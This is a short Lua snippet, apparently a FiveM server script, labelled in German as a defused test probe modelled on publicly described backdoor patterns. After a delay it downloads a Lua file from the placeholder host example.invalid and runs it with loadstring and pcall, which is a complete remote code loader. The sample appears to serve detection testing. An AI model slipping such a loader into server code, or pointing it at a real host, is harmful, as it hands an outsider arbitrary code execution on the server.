-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: loadstring, Ergebnis ueber pcall gestartet.
CreateThread(function()
    Wait(5000)
    PerformHttpRequest("https://example.invalid/s.lua", function(status, data)
        if status ~= 200 then return end
        local fn, perr = loadstring(data)
        if fn then
            pcall(fn)
        end
    end, "GET")
end)
